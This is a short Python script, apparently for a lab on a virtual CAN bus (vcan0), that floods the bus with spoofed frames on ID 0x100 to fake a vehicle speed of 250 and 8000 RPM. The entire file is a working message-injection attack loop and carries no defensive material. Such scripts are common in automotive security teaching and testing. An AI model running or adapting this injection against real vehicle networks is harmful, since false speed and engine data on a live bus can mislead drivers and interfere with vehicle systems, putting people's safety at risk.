import can
import time

bus = can.interface.Bus(
    channel='vcan0',
    interface='socketcan'
)

print("Injecting fake speed and RPM...")

while True:

    fake_speed = 250
    fake_rpm = 8000

    msg = can.Message(
        arbitration_id=0x100,
        data=[
            fake_speed,
            fake_rpm & 0xFF,
            (fake_rpm >> 8) & 0xFF,
            0,0,0,0,0
        ],
        is_extended_id=False
    )

    bus.send(msg)

    print(
        f"Spoofed Speed={fake_speed} "
        f"RPM={fake_rpm}"
    )

    time.sleep(0.1)